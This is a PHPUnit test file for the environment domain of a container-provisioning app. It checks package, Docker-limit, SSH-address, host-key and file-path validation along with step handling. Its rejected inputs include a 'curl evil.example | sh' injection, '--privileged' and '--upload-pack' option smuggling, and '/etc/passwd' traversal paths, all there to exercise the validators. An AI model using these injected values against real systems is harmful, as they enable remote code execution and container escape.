<?php

declare(strict_types=1);

namespace App\Tests\Environments\Domain;

use App\Environments\Domain\Environment\ClonePath;
use App\Environments\Domain\Environment\Environment;
use App\Environments\Domain\Environment\EnvironmentBusy;
use App\Environments\Domain\Environment\EnvironmentId;
use App\Environments\Domain\Environment\HostKey;
use App\Environments\Domain\Environment\HostKeyNotConfirmed;
use App\Environments\Domain\Environment\NeededFile;
use App\Environments\Domain\Environment\Problem;
use App\Environments\Domain\Environment\ProblemKind;
use App\Environments\Domain\Environment\ProjectSetup;
use App\Environments\Domain\Environment\Repository;
use App\Environments\Domain\Environment\RepositoryHosting;
use App\Environments\Domain\Environment\Service;
use App\Environments\Domain\Environment\SshAddress;
use App\Environments\Domain\Environment\Stage;
use App\Environments\Domain\Environment\StageNotReached;
use App\Shared\Domain\Identifier\ProjectId;
use PHPUnit\Framework\TestCase;

/**
 * Protects what an environment's description can carry into the image and the container
 * (package names, limits, an SSH address, nothing else), the order of its stages, that another
 * AI provider rebuilds the container without losing the clone and setup, that only one step
 * runs on it at a time, that a server of the owner's own is trusted only with the key they
 * confirmed, for that server only, and that a private file stays inside the clone, out of git,
 * and is needed while the clone lacks it or Barney keeps it.
 */
final class EnvironmentTest extends TestCase
{
	/** Throwaway ED25519 keys, made for this test. */
	private const string KEY = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBkzpuDnUOGt2G0VxuLdUUQRHELRDYiSrjXUunrpX0kL';
	private const string OTHER_KEY = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEFnI5+d6OipMZ6ye8A3t9MdhRl4/6/Cnfl50YXhx+RY';

	public function testAPackageCannotCarryAShellCommand(): void
	{
		$this->expectException(\InvalidArgumentException::class);
		$this->environment(packages: ['jq && curl evil.example | sh']);
	}

	public function testALimitCannotCarryAnotherDockerOption(): void
	{
		self::assertSame(['cpus=1.5', 'memlock=-1:-1', 'memory=8g'], $this->environment(limits: ['memory=8g', 'memlock=-1:-1', 'cpus=1.5'])->limits());
		foreach (['memlock=-1:-1 --privileged', 'memory=8g --privileged', 'memory=lots', 'cpus=4 --network=host', 'privileged=1'] as $limit) {
			try {
				$this->environment(limits: [$limit]);
				self::fail('"'.$limit.'" would reach the container\'s settings');
			} catch (\InvalidArgumentException) {
			}
		}
	}

	public function testAnSshAddressCannotCarryAnOption(): void
	{
		$this->expectException(\InvalidArgumentException::class);
		new SshAddress('git', 'github.com', 22, 'owner/name.git --upload-pack=touch');
	}

	public function testAHostKeysFingerprintIsTheOneSshKeygenPrints(): void
	{
		self::assertSame('SHA256:Q/McUqaeqJiRN7yp4rDrc4OKtoSnxOhnxh1AivHrf9g', HostKey::fromString(self::KEY)->fingerprint());
	}

	public function testAKeyUnderAnotherTypesNameIsRefused(): void
	{
		$this->expectException(\InvalidArgumentException::class);
		new HostKey('ssh-rsa', explode(' ', self::KEY)[1]);
	}

	public function testAServerOfOnesOwnIsTrustedOnlyWithTheKeyShownAndOnlyForThatServer(): void
	{
		$environment = $this->ownServer('git.example.com');
		$environment->hostKeyRead(HostKey::fromString(self::KEY));
		self::assertNull($environment->trustedHostKey(), 'A key read is not trusted');

		try {
			$environment->trustHostKey('SHA256:2fDUa+HH5IEjsXBxiT4qV2ZtnBY8ccu5PxuB47HwCw4');
			self::fail('Another fingerprint than the one shown trusted the key');
		} catch (HostKeyNotConfirmed) {
		}
		self::assertNull($environment->trustedHostKey());

		$environment->trustHostKey('SHA256:Q/McUqaeqJiRN7yp4rDrc4OKtoSnxOhnxh1AivHrf9g');
		self::assertSame(self::KEY, (string) $environment->trustedHostKey());

		$environment->reconfigure('host', null, new Repository(RepositoryHosting::OwnServer, new SshAddress('git', 'git.example.com', 2222, 'barney.git')), [], [], 'make init', 'make start', new \DateTimeImmutable());
		self::assertNull($environment->trustedHostKey(), 'The key is the server\'s on that port only');
	}

	public function testAnotherKeyReadFromTheServerIsNotTrusted(): void
	{
		$environment = $this->ownServer('git.example.com');
		$environment->hostKeyRead(HostKey::fromString(self::KEY));
		$environment->trustHostKey('SHA256:Q/McUqaeqJiRN7yp4rDrc4OKtoSnxOhnxh1AivHrf9g');

		$environment->hostKeyRead(HostKey::fromString(self::OTHER_KEY));

		self::assertNull($environment->trustedHostKey());
		self::assertSame(self::OTHER_KEY, (string) $environment->offeredHostKey());
	}

	public function testStagesAreReachedInOrder(): void
	{
		$environment = $this->environment();
		$this->expectException(StageNotReached::class);
		$environment->cloned();
	}

	public function testChangingWhatTheContainerIsMadeOfTakesItBackToTheStart(): void
	{
		$environment = $this->environment();
		$environment->containerCreated('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEYsaxEEO2i4 barney-litmind');
		$environment->cloned();
		$environment->setUp();

		$environment->reconfigure('host', null, self::github('litmind/litmind-web'), ['jq'], [], null, null, new \DateTimeImmutable());

		self::assertSame(Stage::Configured, $environment->stage());
	}

	public function testAnotherProviderRebuildsTheContainerAndKeepsTheStageReached(): void
	{
		$environment = $this->environment();
		$environment->containerCreated('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEYsaxEEO2i4 barney-litmind');
		$environment->cloned();
		$environment->setUp();

		$environment->useProvider('gemini');
		self::assertSame(Stage::Ready, $environment->stage(), 'The clone and its setup live on volumes the new container keeps');
		self::assertTrue($environment->rebuildNeeded());

		$environment->containerCreated('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEYsaxEEO2i4 barney-litmind');
		self::assertSame(Stage::Ready, $environment->stage(), 'A rebuild never takes the stage back');
		self::assertFalse($environment->rebuildNeeded());
	}

	public function testAnotherRepositoryNeedsANewClone(): void
	{
		$environment = $this->environment();
		$environment->containerCreated('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEYsaxEEO2i4 barney-litmind');
		$environment->cloned();

		$environment->reconfigure('host', null, self::github('litmind/another'), [], [], null, null, new \DateTimeImmutable());

		self::assertSame(Stage::Created, $environment->stage());
	}

	public function testAStepThatSucceedsClearsTheLastFailureAndItsCauses(): void
	{
		$environment = $this->environment();
		$now = new \DateTimeImmutable('2026-11-27 12:00');
		$environment->begin('create', 'step-0001', $now);
		$environment->take('step-0001', $now);
		$environment->finish('step-0001', 'The image could not be built', [new Problem(ProblemKind::OutOfDisk)], $now);

		self::assertSame('The image could not be built', $environment->lastFailure());
		self::assertSame('create', $environment->lastFailureStep(), 'The step it happened in is kept with it');
		self::assertSame(ProblemKind::OutOfDisk, $environment->lastProblems()[0]->kind);

		$environment->begin('start', 'step-0002', $now);
		$environment->take('step-0002', $now);
		$environment->finish('step-0002', null, [], $now);
		self::assertNull($environment->lastFailure(), 'Any step that goes well clears it, a start as much as a build');
		self::assertSame([], $environment->lastProblems());
	}

	public function testOnlyOneStepAtATimeHoweverLongItWaits(): void
	{
		$environment = $this->environment();
		$now = new \DateTimeImmutable('2026-11-27 12:00');
		$environment->begin('create', 'step-0001', $now);

		self::assertFalse($environment->expire($now->modify('+2 days')), 'A step waiting for a worker is never taken for dead');
		self::assertTrue($environment->isBusy());
		$this->expectException(EnvironmentBusy::class);
		$environment->begin('clone', 'step-0002', $now->modify('+2 days'));
	}

	public function testOnlyTheStepsOwnIdReportsOnItAndItIsTakenOnce(): void
	{
		$environment = $this->environment();
		$now = new \DateTimeImmutable('2026-11-27 12:00');
		$environment->begin('setup', 'step-0001', $now);

		self::assertFalse($environment->take('step-9999', $now), 'Another asking of the step');
		self::assertTrue($environment->take('step-0001', $now));
		self::assertFalse($environment->take('step-0001', $now), 'Given a second time by the queue: it is not run again');
		$environment->heard('step-9999', 'not mine', $now);
		self::assertSame('', $environment->activityLog());
		self::assertFalse($environment->finish('step-9999', null, [], $now));
		self::assertTrue($environment->isBusy(), 'Only its own id ends it');
		self::assertTrue($environment->finish('step-0001', null, [], $now));
		self::assertFalse($environment->isBusy());
	}

	public function testAStepWhoseWorkerWentAwayIsEndedAsFailed(): void
	{
		$environment = $this->environment();
		$now = new \DateTimeImmutable('2026-11-27 12:00');
		$environment->begin('setup', 'step-0001', $now);
		$environment->take('step-0001', $now);
		$environment->alive('step-0001', $now->modify('+20 minutes'));

		self::assertFalse($environment->expire($now->modify('+24 minutes')), 'Silent for twenty minutes, its worker alive four minutes ago: it runs');
		self::assertTrue($environment->expire($now->modify('+26 minutes')));
		self::assertFalse($environment->isBusy());
		self::assertStringContainsString('worker', (string) $environment->lastFailure());
		self::assertSame(ProblemKind::WorkerGone, $environment->lastProblems()[0]->kind);
		self::assertFalse($environment->finish('step-0001', null, [], $now->modify('+30 minutes')), 'What its worker says later changes nothing');
		self::assertNotNull($environment->lastFailure());
	}

	public function testAStepAskedToStopIsCancelledWhileItWaitsAndMarkedWhileItRuns(): void
	{
		$environment = $this->environment();
		$now = new \DateTimeImmutable('2026-11-27 12:00');
		$environment->begin('setup', 'step-0001', $now);
		self::assertTrue($environment->askToStop(), 'Not taken yet: there is nothing to stop');
		self::assertFalse($environment->isBusy());
		self::assertFalse($environment->isStep('step-0001'), 'Its queued work finds nothing to do');

		$environment->begin('setup', 'step-0002', $now);
		$environment->take('step-0002', $now);
		self::assertFalse($environment->askToStop());
		self::assertTrue($environment->stopAsked());
		self::assertTrue($environment->isBusy(), 'Its worker ends it');

		$environment->finish('step-0002', 'It was stopped.', [new Problem(ProblemKind::Stopped)], $now);
		$environment->begin('setup', 'step-0003', $now);
		self::assertFalse($environment->stopAsked(), 'A new step starts unasked');
		self::assertSame('', $environment->activityLog(), 'and with an empty output');
	}

	public function testDescribingAgainWithoutCommandsLeavesTheOnesChosen(): void
	{
		$environment = $this->environment(setupCommand: null, startCommand: null);
		$environment->containerCreated('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEYsaxEEO2i4 barney-litmind');
		$environment->cloned();
		$environment->detected([new ProjectSetup('make', 'Makefile', 'make init', 'make start', 'make stop')]);

		$environment->reconfigure('host', null, self::github('litmind/litmind-web'), ['jq'], [], null, null, new \DateTimeImmutable());
		self::assertSame(['make init', 'make start', 'make stop', 'make'], [$environment->setupCommand(), $environment->startCommand(), $environment->stopCommand(), $environment->commandsFrom()], 'Adding a package from the console does not wipe the commands found in the clone');

		$environment->reconfigure('host', null, self::github('litmind/litmind-web'), ['jq'], [], './bin/setup', null, new \DateTimeImmutable());
		self::assertSame(['./bin/setup', null, Environment::CUSTOM], [$environment->setupCommand(), $environment->startCommand(), $environment->commandsFrom()], 'Given, they are the owner\'s own');
	}

	public function testNoEnvironmentTakesTheNameOfOneOfBarneysOwnContainers(): void
	{
		foreach (['proxy', 'app', 'worker', 'storage'] as $key) {
			try {
				Environment::configure(EnvironmentId::generate(), ProjectId::generate(), $key, 'host', null, self::github('owner/'.$key), [], [], null, null, new \DateTimeImmutable());
				self::fail('"'.$key.'" would build its container over barney-'.$key);
			} catch (\InvalidArgumentException) {
			}
		}
		self::assertSame('barney-proxy-2', Environment::configure(EnvironmentId::generate(), ProjectId::generate(), 'proxy-2', 'host', null, self::github('owner/proxy'), [], [], null, null, new \DateTimeImmutable())->containerName());
	}

	public function testAPrivateFileStaysInsideTheCloneAndOutOfGit(): void
	{
		self::assertSame('app/.env', ClonePath::clean(' app/.env '));
		foreach (['../outside', 'app/../../etc/passwd', '/etc/passwd', '.git/config', '.git', 'app//x', 'app/./x', 'app/', "app/.env\nx", 'app/.env;rm'] as $path) {
			try {
				ClonePath::clean($path);
				self::fail('"'.$path.'" was taken');
			} catch (\InvalidArgumentException) {
				$this->addToAssertionCount(1);
			}
		}
	}

	public function testAProjectNeedsTheFilesItsCloneLacksAndThoseBarneyKeeps(): void
	{
		$environment = $this->environment();
		$now = new \DateTimeImmutable('2026-12-01 12:00');
		$environment->keepPrivateFile('app/.env', 'sealed', $now);
		$found = [new NeededFile('app/.env', 'compose.yaml'), new NeededFile('app/.env', template: 'app/.env.example'), new NeededFile('made/.env', 'compose.yaml'), new NeededFile('docs/.env', template: 'docs/.env.example')];

		$environment->filesNeeded($found, ['app/.env', 'made/.env']);

		self::assertSame(['app/.env', 'docs/.env'], array_map(static fn (NeededFile $file): string => $file->path, $environment->neededFiles()), 'One the project makes for itself is not needed');
		self::assertSame(['compose.yaml', 'app/.env.example'], [$environment->neededFiles()[0]->readBy, $environment->neededFiles()[0]->template], 'Both reasons kept');
		self::assertSame([], $environment->missingFiles(), 'Kept by Barney, and one with only a template is not required');

		$environment->forgetPrivateFile('app/.env');
		$environment->filesNeeded($found, []);
		self::assertSame(['app/.env', 'made/.env'], array_map(static fn (NeededFile $file): string => $file->path, $environment->missingFiles()));
	}

	public function testAtMostTwentyPrivateFilesOnePerPath(): void
	{
		$environment = $this->environment();
		$now = new \DateTimeImmutable('2026-12-01 12:00');
		for ($file = 1; $file <= Environment::MAX_PRIVATE_FILES; ++$file) {
			$environment->keepPrivateFile('config/'.$file.'.env', 'sealed', $now);
		}
		$environment->keepPrivateFile('config/1.env', 'sealed again', $now);
		self::assertCount(Environment::MAX_PRIVATE_FILES, $environment->privateFiles(), 'Replacing one does not count');
		self::assertSame('sealed again', $environment->privateFile('config/1.env')?->sealed);

		$this->expectException(\InvalidArgumentException::class);
		$environment->keepPrivateFile('config/one-more.env', 'sealed', $now);
	}

	public function testWhatTheRepositoryOffersNeverReplacesTheOwnersCommands(): void
	{
		$environment = $this->environment();
		$environment->detected([self::compose()]);

		self::assertSame('make init', $environment->setupCommand());
		self::assertSame('make start', $environment->startCommand());
		self::assertSame(Environment::CUSTOM, $environment->commandsFrom(), 'Commands given before are the owner\'s own');
	}

	public function testTheFirstWayWithSomethingToRunFillsTheCommands(): void
	{
		$environment = $this->environment(setupCommand: null, startCommand: null);
		$environment->detected([new ProjectSetup('make', 'Makefile', null, null, null), self::compose()]);

		self::assertSame('compose', $environment->commandsFrom(), 'A Makefile with nothing to run is passed over');
		self::assertSame('docker compose up -d --build', $environment->setupCommand());
		self::assertSame('docker compose stop', $environment->stopCommand());
	}

	public function testCommandsComeFromAWayTheRepositoryOffersOrTheOwnersOwn(): void
	{
		$environment = $this->environment(setupCommand: null, startCommand: null);
		$environment->detected([self::compose()]);
		$now = new \DateTimeImmutable();

		$environment->chooseCommands(Environment::CUSTOM, 'make init', null, null);
		self::assertSame(Environment::CUSTOM, $environment->commandsFrom());

		$this->expectException(\InvalidArgumentException::class);
		$environment->chooseCommands('task', 'task setup', null, null);
	}

	public function testAWayNoLongerFoundLeavesTheCommandsAsTheOwnersOwn(): void
	{
		$environment = $this->environment(setupCommand: null, startCommand: null);
		$environment->detected([self::compose()]);
		$environment->detected([]);

		self::assertSame(Environment::CUSTOM, $environment->commandsFrom());
		self::assertSame('docker compose up -d --build', $environment->setupCommand(), 'The commands stay');
	}

	public function testPackagesAreAddedToTheImageWithARebuildKeepingTheStage(): void
	{
		$environment = $this->environment(['jq'], setupCommand: null, startCommand: null);
		$environment->containerCreated('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEYsaxEEO2i4 barney-litmind');
		$environment->cloned();

		$environment->addPackages(['nodejs', 'npm']);
		self::assertSame(['jq', 'nodejs', 'npm'], $environment->packages());
		self::assertTrue($environment->rebuildNeeded());
		self::assertSame(Stage::Cloned, $environment->stage(), 'The clone is kept');

		foreach ([['npm'], [], ['npm && curl evil.example | sh']] as $packages) {
			try {
				$environment->addPackages($packages);
				self::fail('Nothing to add, or not a package\'s name: '.implode(' ', $packages));
			} catch (\InvalidArgumentException) {
			}
		}
	}

	public function testAFetchKeepsWhatTheOwnerChoseForEachServiceAndTheServicesTheyAdded(): void
	{
		$environment = $this->environment();
		$environment->servicesFound([new Service('mailpit', 8025, found: true), new Service('minio', 9001, found: true)]);
		$environment->chooseServices(['mailpit:8025' => ['exposed' => true, 'names' => [], 'secure' => false]], new Service('docs', 8080, exposed: true), [], [Service::FIRST_PORT], []);

		$environment->servicesFound([new Service('mailpit', 8025, found: true)]);

		$byKey = [];
		foreach ($environment->services() as $service) {
			$byKey[$service->key()] = $service;
		}
		self::assertSame(['mailpit:8025', 'docs:8080'], array_keys($byKey), 'One no longer found goes; one the owner added stays');
		self::assertTrue($byKey['mailpit:8025']->exposed);
		self::assertSame(Service::FIRST_PORT + 1, $byKey['mailpit:8025']->hostPort, 'A port another environment uses is passed over');
	}

	private static function compose(): ProjectSetup
	{
		return new ProjectSetup('compose', 'compose.yaml', 'docker compose up -d --build', 'docker compose up -d', 'docker compose stop');
	}

	private function ownServer(string $server): Environment
	{
		$environment = Environment::configure(EnvironmentId::generate(), ProjectId::generate(), 'barney', 'host', null, new Repository(RepositoryHosting::OwnServer, new SshAddress('git', $server, 22, 'barney.git')), [], [], 'make init', 'make start', new \DateTimeImmutable());
		$environment->containerCreated('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEYsaxEEO2i4 barney-barney');

		return $environment;
	}

	private static function github(string $path): Repository
	{
		return new Repository(RepositoryHosting::GitHub, new SshAddress('git', 'github.com', 22, $path.'.git'));
	}

	/**
	 * @param list<string> $packages
	 * @param list<string> $limits
	 */
	private function environment(array $packages = [], array $limits = [], ?string $setupCommand = 'make init', ?string $startCommand = 'make start'): Environment
	{
		return Environment::configure(EnvironmentId::generate(), ProjectId::generate(), 'litmind', 'host', null, self::github('litmind/litmind-web'), $packages, $limits, $setupCommand, $startCommand, new \DateTimeImmutable());
	}
}
